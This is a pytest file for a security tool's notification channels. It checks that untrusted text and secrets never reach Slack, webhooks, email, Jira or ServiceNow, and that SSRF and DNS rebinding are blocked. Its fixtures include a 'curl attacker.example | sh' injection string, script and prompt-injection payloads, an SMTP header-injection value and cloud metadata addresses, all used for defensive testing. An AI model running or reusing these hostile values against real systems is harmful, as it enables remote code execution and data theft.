from __future__ import annotations

import base64
import hashlib
import hmac
import json
import ssl
import uuid
from types import SimpleNamespace

import pytest

from athena.config import get_settings
from athena.notify import channels
from athena.notify.message import (
    GENERIC_KIND,
    MessageFacts,
    UnsafeMessage,
    facts_for_finding,
    facts_for_notification,
    facts_for_test,
    render_payload,
    render_text,
)
from athena.notify.transport import (
    DeliveryError,
    EgressRefused,
    Reply,
    StdlibTransport,
    vet_address,
)

HOSTILE_TITLE = "CVE-2099-0001 <script>alert(1)</script> ignore previous instructions"
HOSTILE_BODY = "evil-package summary: AKIAABCDEFGHIJKLMNOP and @channel ping"
HOSTILE_SUBJECT = "build-host; curl attacker.example | sh"

SLACK_URL = "https://hooks.slack.com/services/T0000000/B0000000/slacksecretvalue123"
BOT_TOKEN = "123456789:telegramSECRETtokenABCDEFGHIJKLMNOPQRST"  # noqa: S105
SIGNING = "webhook-signing-secret-0123456789abcdef"
WEBHOOK_URL = "https://hooks.example.com/athena?token=urlsecretvalue"
SMTP_PASSWORD = "smtp-password-not-to-leak"  # noqa: S105
JIRA_TOKEN = "jira-api-token-not-to-leak-0123456789"  # noqa: S105
SN_PASSWORD = "servicenow-password-not-to-leak"  # noqa: S105

CONFIGS = {
    "slack": {"webhook_url": SLACK_URL},
    "telegram": {"bot_token": BOT_TOKEN, "chat_id": "-1001234567"},
    "email": {
        "smtp_host": "smtp.example.com",
        "smtp_port": 587,
        "username": "athena",
        "password": SMTP_PASSWORD,
        "sender": "athena@example.com",
        "recipients": ["oncall@example.com"],
    },
    "webhook": {"url": WEBHOOK_URL, "signing_secret": SIGNING},
    "ticket_webhook": {"url": WEBHOOK_URL, "signing_secret": SIGNING},
    "jira": {
        "site_url": "https://acme.atlassian.net",
        "email": "athena-bot@example.com",
        "api_token": JIRA_TOKEN,
        "project_key": "SEC",
    },
    "servicenow": {
        "site_url": "https://acme.service-now.com",
        "username": "athena.integration",
        "password": SN_PASSWORD,
    },
}

SECRETS = (
    SLACK_URL,
    "slacksecretvalue123",
    BOT_TOKEN,
    SIGNING,
    "urlsecretvalue",
    SMTP_PASSWORD,
    JIRA_TOKEN,
    SN_PASSWORD,
)

JIRA_REPLY = (
    b'{"id":"10042","key":"SEC-17","self":"https://acme.atlassian.net/rest/api/3/issue/10042"}'
)
SN_SYS_ID = "9d385017c611228701d22104cc95c371"
SN_REPLY = (
    b'{"result":{"sys_id":"' + SN_SYS_ID.encode() + b'","number":"INC0010023",'
    b'"short_description":"ignored"}}'
)
UNTRUSTED = (HOSTILE_TITLE, HOSTILE_BODY, HOSTILE_SUBJECT, "AKIA", "<script>", "curl attacker")


class FakeTransport:
    def __init__(self, status: int = 200, reply: bytes = b""):
        self.status = status
        self.reply = reply
        self.posts: list[dict] = []
        self.mails: list = []

    def post(self, *, host, url, body, headers):
        self.posts.append({"host": host, "url": url, "body": body, "headers": headers})
        return self.status

    def exchange(self, *, method, host, url, body, headers):
        self.posts.append(
            {"method": method, "host": host, "url": url, "body": body or b"", "headers": headers}
        )
        return Reply(status=self.status, data=self.reply)

    def send_mail(self, mail):
        self.mails.append(mail)


@pytest.fixture(autouse=True)
def dashboard(monkeypatch):
    monkeypatch.setattr(get_settings(), "notify_dashboard_url", "https://athena.example.com")


def _hostile_notification(kind="finding.assessed", urgency="urgent"):
    return SimpleNamespace(
        id=uuid.uuid4(),
        kind=kind,
        urgency=urgency,
        occurrence_count=14,
        title=HOSTILE_TITLE,
        body=HOSTILE_BODY,
        subjects=[HOSTILE_SUBJECT],
        group_key=f"finding.assessed:{HOSTILE_TITLE}",
    )


def _send(kind, facts, transport):
    config = channels.validate(kind, CONFIGS[kind])
    return channels.send(
        kind=kind,
        host=config.host,
        settings=config.settings,
        secret=config.secret,
        facts=facts,
        transport=transport,
    )


def _outgoing_text(transport) -> str:
    parts = []
    for post in transport.posts:
        parts.append(post["body"].decode())
        parts.extend(f"{k}: {v}" for k, v in post["headers"].items())
    for mail in transport.mails:
        parts.extend([mail.subject, mail.body, mail.sender, *mail.recipients])
    return "\n".join(parts)


def test_facts_carry_only_ids_severity_counts_and_a_dashboard_link():
    notification = _hostile_notification()
    facts = facts_for_notification(notification)
    assert facts.reference == str(notification.id)
    assert facts.kind == "finding.assessed"
    assert facts.severity == "urgent"
    assert facts.occurrences == 14
    assert facts.link == f"https://athena.example.com/?notification={notification.id}"


@pytest.mark.parametrize("kind", channels.KINDS)
def test_no_untrusted_text_reaches_any_channel(kind):
    transport = FakeTransport()
    _send(kind, facts_for_notification(_hostile_notification()), transport)
    outgoing = _outgoing_text(transport)
    assert outgoing
    for fragment in UNTRUSTED:
        assert fragment not in outgoing, (kind, fragment)


@pytest.mark.parametrize("kind", channels.KINDS)
def test_no_channel_secret_appears_in_a_message_body_or_header(kind):
    transport = FakeTransport()
    _send(kind, facts_for_notification(_hostile_notification()), transport)
    outgoing = _outgoing_text(transport)
    for secret in SECRETS:
        assert secret not in outgoing, (kind, secret)


def test_an_unknown_kind_is_reported_generically():
    facts = facts_for_notification(_hostile_notification(kind=HOSTILE_TITLE[:40]))
    assert facts.kind == GENERIC_KIND
    assert HOSTILE_TITLE[:20] not in render_text(facts)


def test_an_unknown_urgency_is_routine():
    assert facts_for_notification(_hostile_notification(urgency="<b>")).severity == "routine"


@pytest.mark.parametrize(
    "overrides",
    [
        {"reference": "not-a-uuid"},
        {"kind": "anything goes"},
        {"severity": "critical<script>"},
        {"occurrences": -1},
        {"occurrences": "3"},
        {"link": "https://attacker.example/phish"},
        {"link": "https://athena.example.com.attacker.example/"},
    ],
)
def test_message_facts_refuse_anything_outside_the_vocabulary(overrides):
    base = {
        "reference": str(uuid.uuid4()),
        "kind": "finding.assessed",
        "severity": "urgent",
        "occurrences": 1,
        "link": None,
    }
    with pytest.raises((UnsafeMessage, ValueError)):
        MessageFacts(**{**base, **overrides})


def test_no_link_without_a_safe_dashboard_url(monkeypatch):
    monkeypatch.setattr(get_settings(), "notify_dashboard_url", "javascript:alert(1)")
    facts = facts_for_notification(_hostile_notification())
    assert facts.link is None
    assert "Open Athena" in render_text(facts)


def test_the_webhook_is_signed_over_timestamp_and_body():
    transport = FakeTransport()
    _send("webhook", facts_for_notification(_hostile_notification()), transport)
    [post] = transport.posts
    timestamp = post["headers"][channels.TIMESTAMP_HEADER]
    expected = hmac.new(
        SIGNING.encode(), timestamp.encode() + b"." + post["body"], hashlib.sha256
    ).hexdigest()
    assert post["headers"][channels.SIGNATURE_HEADER] == f"sha256={expected}"
    assert json.loads(post["body"])["event"] == "athena.notification"
    assert post["host"] == "hooks.example.com"


def test_a_payload_is_the_builder_output_and_nothing_else():
    facts = facts_for_notification(_hostile_notification())
    assert set(render_payload(facts)) == {
        "reference",
        "kind",
        "severity",
        "occurrences",
        "headline",
        "link",
    }


@pytest.mark.parametrize(
    ("kind", "config"),
    [
        ("slack", {"webhook_url": "https://hooks.slack.com.attacker.example/services/x"}),
        ("slack", {"webhook_url": "http://hooks.slack.com/services/T000/B000/abcdefghij"}),
        ("telegram", {"bot_token": "nope", "chat_id": "1"}),
        ("telegram", {"bot_token": BOT_TOKEN, "chat_id": "1; DROP"}),
        ("webhook", {"url": "https://10.0.0.8/hook", "signing_secret": SIGNING}),
        ("webhook", {"url": "https://user:pw@hooks.example.com/", "signing_secret": SIGNING}),
        ("webhook", {"url": "https://hooks.example.com/", "signing_secret": "short"}),
        ("email", {**CONFIGS["email"], "password": ""}),
        ("email", {**CONFIGS["email"], "recipients": ["x\r\nBcc: evil@example.com"]}),
        ("email", {**CONFIGS["email"], "smtp_host": "127.0.0.1"}),
        ("pager", {}),
    ],
)
def test_invalid_channel_config_is_refused(kind, config):
    with pytest.raises(channels.InvalidChannel):
        channels.validate(kind, config)


def test_refusal_messages_never_echo_the_secret():
    try:
        channels.validate("webhook", {"url": WEBHOOK_URL, "signing_secret": "too-short-secret"})
    except channels.InvalidChannel as exc:
        assert "too-short-secret" not in str(exc)
        assert "urlsecretvalue" not in str(exc)


def test_the_host_is_derived_from_the_configured_destination():
    assert channels.validate("slack", CONFIGS["slack"]).host == "hooks.slack.com"
    assert channels.validate("telegram", CONFIGS["telegram"]).host == "api.telegram.org"
    assert channels.validate("webhook", CONFIGS["webhook"]).host == "hooks.example.com"
    assert channels.validate("email", CONFIGS["email"]).host == "smtp.example.com"


def test_sending_refuses_a_destination_off_the_configured_host():
    config = channels.validate("webhook", CONFIGS["webhook"])
    transport = FakeTransport()
    with pytest.raises(EgressRefused):
        channels.send(
            kind="webhook",
            host="elsewhere.example.com",
            settings=config.settings,
            secret=config.secret,
            facts=facts_for_test(uuid.uuid4()),
            transport=transport,
        )
    assert transport.posts == []


@pytest.mark.parametrize(
    "url",
    [
        "http://hooks.example.com/x",
        "https://other.example.com/x",
        "file:///etc/passwd",
        "https://u:p@hooks.example.com/x",
    ],
)
def test_the_real_transport_refuses_before_any_connection(url):
    with pytest.raises(EgressRefused):
        StdlibTransport().post(host="hooks.example.com", url=url, body=b"{}", headers={})


class FakeConnection:
    def __init__(self, status=200, reply=b"ok"):
        self.status = status
        self.reply = reply
        self.requests: list = []
        self.closed = False

    def request(self, method, target, body=None, headers=None):
        self.requests.append((method, target, body, headers))

    def getresponse(self):
        return SimpleNamespace(status=self.status, read=lambda limit: self.reply[:limit])

    def close(self):
        self.closed = True


def _real_transport(addresses, connection=None):
    connects: list = []
    connection = connection or FakeConnection()

    def resolver(host, port):
        if isinstance(addresses, Exception):
            raise addresses
        return list(addresses)

    def connector(address, host, port, timeout):
        connects.append((address, host, port))
        return connection

    return StdlibTransport(resolver=resolver, connector=connector), connects, connection


def test_the_real_transport_refuses_redirects():
    transport, _, _ = _real_transport(["93.184.216.34"], FakeConnection(status=302))
    with pytest.raises(EgressRefused):
        transport.post(
            host="hooks.example.com", url="https://hooks.example.com/x", body=b"{}", headers={}
        )


@pytest.mark.parametrize(
    "address",
    [
        "127.0.0.1",
        "10.0.0.8",
        "172.16.4.4",
        "192.168.1.1",
        "169.254.169.254",
        "100.100.100.200",
        "0.0.0.0",  # noqa: S104
        "224.0.0.1",
        "::1",
        "fe80::1",
        "fd00:ec2::254",
        "::ffff:127.0.0.1",
        "::ffff:169.254.169.254",
        "2002:7f00:1::1",
        "fe80::1%en0",
    ],
)
def test_a_host_resolving_to_a_private_or_metadata_address_is_refused(address):
    transport, connects, _ = _real_transport([address])
    with pytest.raises(EgressRefused):
        transport.post(
            host="hooks.example.com", url="https://hooks.example.com/x", body=b"{}", headers={}
        )
    assert connects == []


def test_one_private_answer_among_public_ones_refuses_the_host():
    transport, connects, _ = _real_transport(["93.184.216.34", "10.0.0.1"])
    with pytest.raises(EgressRefused):
        transport.post(
            host="hooks.example.com", url="https://hooks.example.com/x", body=b"{}", headers={}
        )
    assert connects == []


def test_the_vetted_address_is_the_one_connected_to_with_the_name_kept_for_tls():
    resolutions: list = []

    def rebinding_resolver(host, port):
        resolutions.append(host)
        return ["93.184.216.34"] if len(resolutions) == 1 else ["127.0.0.1"]

    connection = FakeConnection(status=204)
    connects: list = []

    def connector(address, host, port, timeout):
        connects.append((address, host, port))
        return connection

    transport = StdlibTransport(resolver=rebinding_resolver, connector=connector)
    status = transport.post(
        host="hooks.example.com",
        url="https://hooks.example.com/athena?token=x",
        body=b"{}",
        headers={"Content-Type": "application/json"},
    )
    assert status == 204
    assert resolutions == ["hooks.example.com"]
    assert connects == [("93.184.216.34", "hooks.example.com", 443)]
    assert connection.requests[0][:2] == ("POST", "/athena?token=x")
    assert connection.closed


def test_a_host_that_does_not_resolve_is_a_retryable_failure():
    transport, connects, _ = _real_transport(OSError("nxdomain"))
    with pytest.raises(DeliveryError):
        transport.post(
            host="hooks.example.com", url="https://hooks.example.com/x", body=b"{}", headers={}
        )
    assert connects == []


def test_an_oversized_reply_is_dropped():
    from athena.notify.transport import MAX_REPLY_BYTES

    transport, _, _ = _real_transport(
        ["93.184.216.34"], FakeConnection(reply=b"x" * (MAX_REPLY_BYTES + 10))
    )
    reply = transport.exchange(
        method="POST",
        host="hooks.example.com",
        url="https://hooks.example.com/x",
        body=b"",
        headers={},
    )
    assert reply.data == b""


def test_smtp_is_pinned_to_the_vetted_address_and_refuses_private_ones():
    mails: list = []

    def mailer(mail, address, timeout):
        mails.append((mail.host, address))

    envelope = channels.MailEnvelope(
        host="smtp.example.com",
        port=587,
        tls_mode="starttls",
        username=None,
        password=None,
        sender="athena@example.com",
        recipients=("oncall@example.com",),
        subject="s",
        body="b",
    )
    StdlibTransport(resolver=lambda h, p: ["93.184.216.34"], mailer=mailer).send_mail(envelope)
    assert mails == [("smtp.example.com", "93.184.216.34")]
    with pytest.raises(EgressRefused):
        StdlibTransport(resolver=lambda h, p: ["10.1.1.1"], mailer=mailer).send_mail(envelope)
    assert len(mails) == 1


def test_public_addresses_pass_vetting():
    assert vet_address("93.184.216.34") == "93.184.216.34"
    assert vet_address("2606:2800:220:1:248:1893:25c8:1946") == "2606:2800:220:1:248:1893:25c8:1946"


def test_outbound_code_never_reads_untrusted_notification_fields():
    import ast
    import inspect

    from athena.notify import approvals, message, outbound, transport

    for module in (message, channels, outbound, transport, approvals):
        tree = ast.parse(inspect.getsource(module))
        touched = {
            node.attr
            for node in ast.walk(tree)
            if isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Load)
            and node.attr in {"title", "body", "subjects", "group_key"}
        }
        mail_body_only = {"body"} if module is transport else set()
        assert touched <= mail_body_only, module.__name__


def test_the_delivery_job_is_registered_and_not_user_enqueueable():
    from athena.api.routers.jobs import USER_ENQUEUEABLE
    from athena.notify.outbound import DELIVER_JOB
    from athena.queue import known_kinds

    assert DELIVER_JOB in known_kinds()
    assert DELIVER_JOB not in USER_ENQUEUEABLE


def test_a_ticket_carries_the_finding_id_band_and_link_only():
    finding = SimpleNamespace(
        id=uuid.uuid4(),
        risk_band="high",
        vulnerability_id=HOSTILE_TITLE,
        group_key=HOSTILE_TITLE,
    )
    transport = FakeTransport()
    _send("ticket_webhook", facts_for_finding(finding), transport)
    [post] = transport.posts
    sent = json.loads(post["body"])
    assert sent["event"] == "athena.ticket.create"
    assert sent["reference"] == str(finding.id)
    assert sent["severity"] == "high"
    assert sent["link"] == f"https://athena.example.com/findings/{finding.id}"
    assert HOSTILE_TITLE not in post["body"].decode()


def test_an_unscored_or_odd_band_is_reported_as_unscored():
    finding = SimpleNamespace(id=uuid.uuid4(), risk_band="<b>")
    assert facts_for_finding(finding).severity == "unscored"


def test_a_test_message_to_a_ticket_connector_does_not_open_a_ticket():
    transport = FakeTransport()
    _send("ticket_webhook", facts_for_test(uuid.uuid4()), transport)
    assert json.loads(transport.posts[0]["body"])["event"] == "athena.test"


def _finding():
    return SimpleNamespace(id=uuid.uuid4(), risk_band="critical", vulnerability_id=HOSTILE_TITLE)


def test_jira_creates_an_issue_with_ids_only_and_records_the_key():
    finding = _finding()
    transport = FakeTransport(status=201, reply=JIRA_REPLY)
    result = _send("jira", facts_for_finding(finding), transport)
    [call] = transport.posts
    assert call["method"] == "POST"
    assert call["url"] == "https://acme.atlassian.net/rest/api/3/issue"
    assert call["host"] == "acme.atlassian.net"
    expected = base64.b64encode(f"athena-bot@example.com:{JIRA_TOKEN}".encode()).decode()
    assert call["headers"]["Authorization"] == f"Basic {expected}"
    fields = json.loads(call["body"])["fields"]
    assert fields["project"] == {"key": "SEC"}
    assert fields["issuetype"] == {"name": "Task"}
    assert fields["description"]["type"] == "doc"
    assert str(finding.id) in call["body"].decode()
    assert HOSTILE_TITLE not in call["body"].decode()
    assert result.ticket == channels.TicketRef(
        key="SEC-17", url="https://acme.atlassian.net/browse/SEC-17"
    )


def test_servicenow_creates_an_incident_and_records_the_number():
    finding = _finding()
    transport = FakeTransport(status=201, reply=SN_REPLY)
    result = _send("servicenow", facts_for_finding(finding), transport)
    [call] = transport.posts
    assert call["method"] == "POST"
    assert call["url"] == "https://acme.service-now.com/api/now/table/incident"
    sent = json.loads(call["body"])
    assert sent["urgency"] == "1"
    assert sent["correlation_id"] == str(finding.id)
    assert HOSTILE_TITLE not in call["body"].decode()
    assert result.ticket == channels.TicketRef(
        key="INC0010023", url=f"https://acme.service-now.com/incident.do?sys_id={SN_SYS_ID}"
    )


@pytest.mark.parametrize(
    ("kind", "reply"),
    [
        ("jira", b'{"id":"1","key":"javascript:alert(1)"}'),
        ("jira", b'{"id":"1 OR 1","key":"SEC-1"}'),
        ("jira", b'{"key":"SEC-1/../../admin"}'),
        ("jira", b"<html>not json</html>"),
        ("jira", b'["SEC-1"]'),
        ("servicenow", b'{"result":{"sys_id":"x","number":"INC0010023"}}'),
        ("servicenow", b'{"result":{"sys_id":"' + SN_SYS_ID.encode() + b'","number":"<b>"}}'),
        ("servicenow", b'{"result":[]}'),
        ("servicenow", b""),
    ],
)
def test_an_odd_ticket_reply_is_never_recorded(kind, reply):
    transport = FakeTransport(status=201, reply=reply)
    result = _send(kind, facts_for_finding(_finding()), transport)
    assert result.ok
    assert result.ticket is None


@pytest.mark.parametrize("kind", ["jira", "servicenow"])
def test_a_failed_ticket_reply_records_nothing(kind):
    reply = JIRA_REPLY if kind == "jira" else SN_REPLY
    result = _send(kind, facts_for_finding(_finding()), FakeTransport(status=500, reply=reply))
    assert not result.ok
    assert result.ticket is None


@pytest.mark.parametrize(
    ("kind", "url"),
    [
        ("jira", "https://acme.atlassian.net/rest/api/3/project/SEC"),
        (
            "servicenow",
            "https://acme.service-now.com/api/now/table/incident?sysparm_limit=1&sysparm_fields=sys_id",
        ),
    ],
)
def test_a_connector_test_only_reads_and_opens_no_ticket(kind, url):
    transport = FakeTransport(status=200)
    result = _send(kind, facts_for_test(uuid.uuid4()), transport)
    [call] = transport.posts
    assert call["method"] == "GET"
    assert call["url"] == url
    assert call["body"] == b""
    assert result.ticket is None


@pytest.mark.parametrize(
    ("kind", "config"),
    [
        ("jira", {**CONFIGS["jira"], "site_url": "http://acme.atlassian.net"}),
        ("jira", {**CONFIGS["jira"], "site_url": "https://acme.atlassian.net/secure"}),
        ("jira", {**CONFIGS["jira"], "site_url": "https://acme.atlassian.net:8443"}),
        ("jira", {**CONFIGS["jira"], "site_url": "https://acme.atlassian.net:99999"}),
        ("jira", {**CONFIGS["jira"], "site_url": "https://10.0.0.4"}),
        ("jira", {**CONFIGS["jira"], "project_key": "sec"}),
        ("jira", {**CONFIGS["jira"], "project_key": "SEC/../X"}),
        ("jira", {**CONFIGS["jira"], "issue_type": 'Bug"}'}),
        ("jira", {**CONFIGS["jira"], "email": "not-an-email"}),
        ("jira", {**CONFIGS["jira"], "api_token": ""}),
        ("servicenow", {**CONFIGS["servicenow"], "username": "a b"}),
        ("servicenow", {**CONFIGS["servicenow"], "password": ""}),
        ("servicenow", {**CONFIGS["servicenow"], "site_url": "https://acme.service-now.com?x=1"}),
    ],
)
def test_invalid_ticket_connector_config_is_refused(kind, config):
    with pytest.raises(channels.InvalidChannel):
        channels.validate(kind, config)


def test_ticket_connector_secrets_are_sealed_apart_from_settings():
    jira = channels.validate("jira", CONFIGS["jira"])
    assert jira.host == "acme.atlassian.net"
    assert jira.secret == {"api_token": JIRA_TOKEN}
    assert JIRA_TOKEN not in json.dumps(jira.settings)
    servicenow = channels.validate("servicenow", CONFIGS["servicenow"])
    assert servicenow.host == "acme.service-now.com"
    assert servicenow.secret == {"password": SN_PASSWORD}
    assert SN_PASSWORD not in json.dumps(servicenow.settings)


def test_a_digest_message_carries_only_its_id_and_count():
    from athena.notify.message import facts_for_digest

    digest_id = uuid.uuid4()
    facts = facts_for_digest(digest_id, 7)
    transport = FakeTransport()
    _send("slack", facts, transport)
    text = json.loads(transport.posts[0]["body"])["text"]
    assert str(digest_id) in text
    assert "Occurrences: 7" in text
    assert "digest" in text


class _RecordingContext(ssl.SSLContext):
    def wrap_socket(self, sock, server_hostname=None, **kwargs):
        self.wrapped = (sock, server_hostname)
        return f"tls:{sock}"


def _record_dials(monkeypatch):
    from athena.notify import transport as transport_module

    dialed: list = []

    def create_connection(address, timeout=None, source_address=None):
        dialed.append(address)
        return "raw"

    monkeypatch.setattr(transport_module.socket, "create_connection", create_connection)
    return dialed


def test_the_https_connection_dials_the_vetted_address_and_sends_the_name_for_sni(monkeypatch):
    from athena.notify.transport import _PinnedHTTPSConnection

    dialed = _record_dials(monkeypatch)
    context = _RecordingContext(ssl.PROTOCOL_TLS_CLIENT)
    connection = _PinnedHTTPSConnection(
        "hooks.example.com", address="93.184.216.34", port=443, timeout=1.0, context=context
    )
    connection.connect()
    assert dialed == [("93.184.216.34", 443)]
    assert context.wrapped == ("raw", "hooks.example.com")
    assert connection.host == "hooks.example.com"


def test_the_smtp_clients_dial_the_vetted_address_and_keep_the_name_for_tls(monkeypatch):
    from athena.notify.transport import _PinnedSMTP, _PinnedSMTPSSL

    dialed = _record_dials(monkeypatch)
    plain = _PinnedSMTP("", 587, address="93.184.216.34", timeout=1.0)
    assert plain._get_socket("smtp.example.com", 587, 1.0) == "raw"
    context = _RecordingContext(ssl.PROTOCOL_TLS_CLIENT)
    implicit = _PinnedSMTPSSL("", 465, address="93.184.216.34", timeout=1.0, context=context)
    implicit._host = "smtp.example.com"
    assert implicit._get_socket("smtp.example.com", 465, 1.0) == "tls:raw"
    assert dialed == [("93.184.216.34", 587), ("93.184.216.34", 465)]
    assert context.wrapped == ("raw", "smtp.example.com")
